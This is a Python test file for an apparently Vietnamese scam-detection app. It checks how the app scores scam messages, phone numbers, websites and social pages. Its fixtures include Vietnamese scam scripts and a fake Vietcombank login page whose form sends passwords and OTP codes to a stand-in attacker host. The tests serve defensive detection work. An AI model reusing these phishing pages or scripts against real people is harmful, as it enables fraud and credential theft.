"""Phân tích ý đồ, thư viện kịch bản, tra số điện thoại, website, trang mạng xã hội."""
from fastapi.testclient import TestClient

from app import intent, webcheck
from app.lookup import check_phone, check_social
from app.main import app

c = TestClient(app)


def test_library_loaded_with_sources():
    lib = intent.load_library()
    assert len(lib) >= 20
    for it in lib:
        assert it["stages"] and it["handling"] and it["sources"] and it["requires"]


def test_intent_without_obvious_keywords():
    r = intent.rule_intent("alo chị ơi em gửi nhầm cái tin nhắn có mấy con số vào máy chị, chị đọc lại giúp em dãy số đó với")
    assert r["score"] >= 0.8 and any(e["code"] == "give_otp" for e in r["elements"]) and r["evidence"]
    r = intent.rule_intent("dạ bên em cần đối chiếu số dư của anh với hồ sơ, anh chuyển toàn bộ qua tài khoản bên em kiểm tra xong em hoàn lại")
    assert r["score"] >= 0.8 and "kiểm tra" in r["reasoning"]


def test_intent_matches_library_with_reasoning():
    r = intent.rule_intent("Chúc mừng chị trúng một chiếc xe máy, chị chỉ cần đóng trước 10% thuế là bên em giao xe tận nhà")
    assert r["matches"][0]["id"] == "K07" and r["matches"][0]["handling"] and "Điểm mấu chốt" in r["reasoning"]


def test_intent_legit_stays_low():
    for t in ["Mẹ chuyển tiền học phí cho con rồi nhé", "alo chị ơi em giao hàng đây, chị nhận hàng rồi trả tiền mặt cho em",
              "Quý khách vui lòng thanh toán hóa đơn tiền điện qua ứng dụng chính thức"]:
        assert intent.rule_intent(t)["score"] < 0.3, t


def test_message_api_returns_intent():
    r = c.post("/api/scam-check", json={"text": "Bên em cần chị chuyển hết tiền qua tài khoản này để đối chiếu, xong em trả lại ngay"}).json()
    assert r["intent"]["reasoning"] and r["level_code"] == "high"


def test_phone_types_and_limits():
    r = check_phone("0899123456", "tôi là công an quận, chị chuyển tiền vào tài khoản tạm giữ")
    assert r["level_code"] == "high" and r["risk"]["emergency"] and r["info"]["Nhà mạng cấp số (theo đầu số)"] == "MobiFone"
    assert "1414" in " ".join(r["self_check"]) and "Không tra được" in r["info"]["Đăng ký chính chủ"]
    r = check_phone("1900545413", "đọc mã OTP để hủy giao dịch")
    assert r["level_code"] == "high" and "Vietcombank" in r["info"]["Thuộc về"]
    r = check_phone("+375291234567")
    assert r["level_code"] == "medium" and "Belarus" in r["info"]["Mã nước"]
    r = check_phone("0601234567")
    assert r["level_code"] == "medium" and r["verification"]["valid"]["status"] == "suspicious"
    r = check_phone("02438123456")  # không có nội dung → không đủ dữ liệu, KHÔNG báo an toàn
    assert r["risk"]["insufficient_data"] and r["verification"]["valid"]["status"] == "verified"
    assert r["verification"]["ownership"]["status"] == "unknown" and r["risk"]["score_max"] > r["risk"]["score"]


def test_website_content_analysis():
    html = """<html><title>Vietcombank - Xác thực tài khoản</title><body><form action="https://collect.evil.xyz/p">
    <input name="username"><input type="password" name="pass"><input name="otp" placeholder="Mã OTP"></form>
    <a href="/app/vcb-update.apk">Tải ứng dụng</a></body></html>"""
    a = webcheck.analyze_html(html, "vietcombank-xacthuc.top")
    assert {"mật khẩu", "mã OTP"} <= set(a["sensitive_fields"]) and a["brands"] and a["apk"] and a["external_form"]


def test_website_evaluate_offline(monkeypatch):
    fake = {"url": "https://vcb-hotro.top", "host": "vcb-hotro.top", "domain": "vcb-hotro.top", "final_host": "vcb-hotro.top",
            "age": {"ok": True, "registered": "2026-12-10T00:00:00Z", "age_days": 5, "registrar": "X"},
            "first_cert": {"ok": True, "first_seen": "2026-12-10", "age_days": 5}, "tls": {"ok": True, "issuer": "Let's Encrypt",
            "subject": "vcb-hotro.top", "org_validated": False, "issued": "2026-12-10", "issued_days": 5, "expires": "2027-03-10"},
            "redirects": [{"url": "https://vcb-hotro.top", "status": 200}], "fetch_ok": True, "fetch_error": None,
            "content": webcheck.analyze_html('<title>Vietcombank</title><input name="cvv">', "vcb-hotro.top")}
    monkeypatch.setattr(webcheck, "inspect", lambda url: fake)
    s, sig, safe, info = webcheck.evaluate("vcb-hotro.top")
    assert s >= 0.8 and "5 ngày" in info["Ngày đăng ký tên miền"] and "Let's Encrypt" in info["Chứng chỉ SSL hiện tại"]
    r = c.post("/api/check/website", json={"url": "vcb-hotro.top"}).json()
    assert r["level_code"] == "high" and r["info"]["Tên miền"] == "vcb-hotro.top"


def test_social_topic_profile_and_honest_read_status():
    r = check_social("facebook.com/dautu.thongminh", "Đầu tư thông minh",
                     "Tham gia nhóm kín của chuyên gia, lãi 5% mỗi ngày. Nạp tối thiểu 2 triệu. Rút tiền trong 5 phút. "
                     "Cam kết hoàn vốn. Hôm qua anh Hùng lãi 30 triệu.", fetch=False)
    assert r["level_code"] in ("medium", "high") and r["topic_profile"]["money_ratio"] >= 0.4
    assert r["verification"]["ownership"]["status"] == "unknown" and r["transparency_guide"]
    assert r["info"]["Đọc trang công khai"].startswith(("Không đọc được", "Không vào trang"))


def test_image_two_verdicts_checklists_heatmap():
    with open("../frontend/public/mau/bill-gia-mau.jpg", "rb") as f:
        d = c.post("/api/image-check", files={"file": ("b.jpg", f.read(), "image/jpeg")}).json()
    assert d["edit_verdict"]["level"] == "high" and d["ai_verdict"]["text"]
    assert [x["code"] for x in d["edit_checks"]] == ["E1", "E2", "E3", "E4", "E5", "E6"] and len(d["ai_checks"]) == 7
    assert d["heatmap_image"].startswith("data:image/jpeg") and d["elapsed_ms"] < 5000


def test_llm_intent_parses_and_drops_fake_quotes(monkeypatch):
    import io, json as _json
    monkeypatch.setenv("GROQ_API_KEY", "test")
    reply = {"nguoi_yeu_cau": "ban tổ chức", "yeu_cau": ["nộp thuế trước"], "loi_hua": ["trúng xe"], "ap_luc": [],
             "kich_ban": "K07", "muc_rui_ro": 88, "nhan_dinh": "Có dấu hiệu lừa đảo ứng trước phí.", "lap_luan": "Hứa thưởng rồi đòi nộp tiền trước.",
             "bang_chung": ["đóng trước 10% thuế", "câu không có trong nội dung"], "do_chac_chan": "cao"}

    class R(io.BytesIO):
        def __enter__(self):
            return self

        def __exit__(self, *a):
            return False
    monkeypatch.setattr(intent.urllib.request, "urlopen",
                        lambda req, timeout=0: R(_json.dumps({"choices": [{"message": {"content": _json.dumps(reply, ensure_ascii=False)}}]}).encode()))
    r = intent.analyze("Chúc mừng chị trúng xe máy, chị chỉ cần đóng trước 10% thuế là bên em giao xe", "call")
    assert r["engine"].startswith("Groq") and r["score"] == 0.88 and r["evidence"] == ["đóng trước 10% thuế"]
    assert r["matches"][0]["id"] == "K07" and r["assessment"]


def test_website_three_labels_and_feeds():
    from app import lookup, webfeeds
    assert webfeeds.available() == {"phish": True, "popular": True}
    assert webfeeds.popular("www.google.com") and not webfeeds.phishing_listed("google.com")
    r = lookup.check_website("https://vietcombank.com.vn")
    assert r["web_label"]["key"] == "legitimate" and r["dataset_row"]["official_domain_match"] is True
    r = lookup.check_website("1ship.vn")  # có trong Phishing.Database
    assert r["web_label"]["key"] == "phishing" and r["dataset_row"]["in_phishing_feed"]
    r = lookup.check_website("http://vietcombank-hotro-xacthuc.top/login")
    assert r["web_label"]["key"] == "suspicious" and r["risk"]["score"] >= 25  # đáng nghi vẫn cộng điểm (PQ 16/12)
    for k in ("url", "domain", "ssl_status", "domain_age", "brand_similarity", "redirect_count", "form_detected",
              "official_domain_match", "label", "evidence_source"):
        assert k in r["dataset_row"]
